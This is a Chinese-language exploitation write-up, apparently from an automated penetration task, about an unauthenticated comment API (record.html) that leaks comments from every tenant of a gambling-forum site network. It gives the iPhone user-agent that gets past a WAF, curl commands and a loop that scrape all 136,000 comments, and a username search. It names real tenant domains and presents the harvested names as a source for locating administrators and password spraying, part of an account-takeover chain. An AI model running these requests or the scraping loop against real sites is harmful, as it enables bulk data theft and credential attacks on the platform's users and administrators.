# 评论后端 `record.html` 无鉴权跨租户聚合：id=0 直出全平台 13.6 万条评论

## 原理 / 判据

站点为多租户站群，落地页内嵌第三方评论引擎 `lgyPl_v2`（后端 `https://com1.<hash>.com/com/`，
`com2.<hash>.com` 同源同数据，可互换）。公开列表接口 `GET /com/record.html` 在读取侧
**完全没有租户闸门**：

- `id` 就是 `article_id`，全平台自增共用；
- `id=0` 不是「本站」，而是**全平台聚合池**，一次请求返回所有租户的评论；
- 他站评论会被聚合层补上 `fromSiteName`（对方站点名）与 `fromSiteUrl`（对方域名）两个字段，
  本站评论这两个字段为 `null`；
- `key_word` 对 `username` 做**精确等值**检索，跨租户生效。

每条记录还含 `username`、`user_pic`、`content`、`time`、`top`。
该平台 `role==1` 即站点管理员（可删评论），因此这份数据是账号定位 / 口令喷洒的直接字典源。

## 前置条件

- **必须 iPhone 移动端 UA**（桌面 UA 一律 403，是 WAF 的 UA 白名单，不是鉴权）：
  `Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`
- 无需 Cookie / 登录 / token。
- 后端基址从落地页 HTML 中 grep 评论模块脚本取得，形如 `https://com1.<hash>.com/com/`。

## 复现

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
B='https://com1.<hash>.com/com/record.html'

# 1) 全平台聚合池（一发定性）
curl -sk -G "$B" --data-urlencode 'callback=?' --data-urlencode 'id=0' --data-urlencode 'page=1' \
  -H "User-Agent: $UA"
# 200 ?({"data":[30],"page":1,"total":136481,"page_total":4550,...})
# 同页即出现 "fromSiteName":"澳门49官网论坛","fromSiteUrl":"https://49gw.com" 与 fromSiteName:null 交错

# 2) 取多租户高热度样本
curl -sk -G "$B" --data-urlencode 'callback=?' --data-urlencode 'orderby=hot' \
  --data-urlencode 'id=0' --data-urlencode 'page=1' -H "User-Agent: $UA"

# 3) 任意 article id 同样跨租户
curl -sk -G "$B" --data-urlencode 'callback=?' --data-urlencode 'id=88' \
  --data-urlencode 'page=1' -H "User-Agent: $UA"
# total=21476，同页 fromSiteName 横跨 6 个站

# 4) 按用户名精确检索他站用户
curl -sk -G "$B" --data-urlencode 'callback=?' --data-urlencode 'id=0' --data-urlencode 'page=1' \
  --data-urlencode 'key_word=谁是谁的菜' -H "User-Agent: $UA"
# total=10，10 条全部来自同一租户（fromSiteName=神龙点特 / fromSiteUrl=https://733848.com）

# 5) 对照组（本站 article id）
curl -sk -G "$B" --data-urlencode 'callback=?' --data-urlencode 'id=320' \
  --data-urlencode 'page=1' -H "User-Agent: $UA"
# total=18861，30 条 fromSiteName 全为 null

# 6) 全量拖取
for p in $(seq 1 4550); do
  curl -sk -G "$B" --data-urlencode 'callback=?' --data-urlencode 'id=0' \
    --data-urlencode "page=$p" -H "User-Agent: $UA" >> feed.txt
  sleep 0.3
done
```

## 判据 / 失败排查

- 命中：200，JSONP 体含 `"total"` 且远大于单站规模（十万级）、`"page_total"` 数千；
  同页 30 条内 `fromSiteUrl` 出现 ≥2 个不同域名。
- 403 → UA 不是 iPhone（最常见原因，别误判为需要鉴权/Cookie）。
- `total=0` → `key_word` 是精确等值，模糊词必空；或 `id` 不存在。
- 全为 `fromSiteName:null` → 传的是本站 article id，换 `id=0` 或他站 id。
- com1 被限速 → 切 com2（同一数据源）。

## 危害

1. 脚本化可拉走 13.6 万条评论全文（含料单、开奖推荐、联系方式）。
2. `fromSiteName`/`fromSiteUrl` 直接给出同平台其他站的品牌与域名，一轮 `orderby=hot` 即归集
   20 个租户：神龙点特→733848.com、六叔公-唯一心水论坛→69094.com、澳门49官网论坛→49gw.com、
   一马当先→32209.com、49老六网→490474.com、澳门资料库--唯一官网→48z.com、湖心小筑→733894g.com、
   49龙虎门→490484.com 等。
3. `key_word=<username>` 可一次拉出某用户的全部发言、头像、归属站点 → 管理员候选定位与口令派生。
4. 评为中危：数据量大、跨租户、零凭据，但字段非凭证（无手机号/密码哈希）。

## 与其他条目的关系

- 同任务的 `/topic/{article_id}.html` 跨租户直读（id=564）可先刷 `site_id` 地图，再打本接口；
  两处同源缺陷（自增 ID 不绑租户）但入口不同，本接口直接给出租户**域名**，比 site_id 更好用。
- 同一后端的 `login.html`/`state.html` 鉴权缺陷见 id=562：先从这里捞到用户名，再按品牌/昵称
  构造口令去撞登录，是完整接管链的数据前置。

## 实测记录（2026-11-04，平台执行机 curl 直连）

| 请求 | 结果 |
|---|---|
| `id=0 page=1` | 200，total 136479~136481 / page_total 4550，混排多租户 |
| `orderby=hot id=0 page=1` | 200，同页 神龙点特(733848.com)×3、六叔公(69094.com)、澳门49官网论坛、湖心小筑 |
| `id=88 page=1` | 200，total 21476，同页 6 个租户 |
| `key_word=谁是谁的菜` | 200，total 10，全为该用户且全带 733848.com |
| `id=320 page=1`（本站对照） | 200，total 18861，fromSiteName 全 null |

原始请求头/响应体：`/app/data/tasks/10/i2108/leak_evidence/req_*.hdr`、`resp_*.txt`。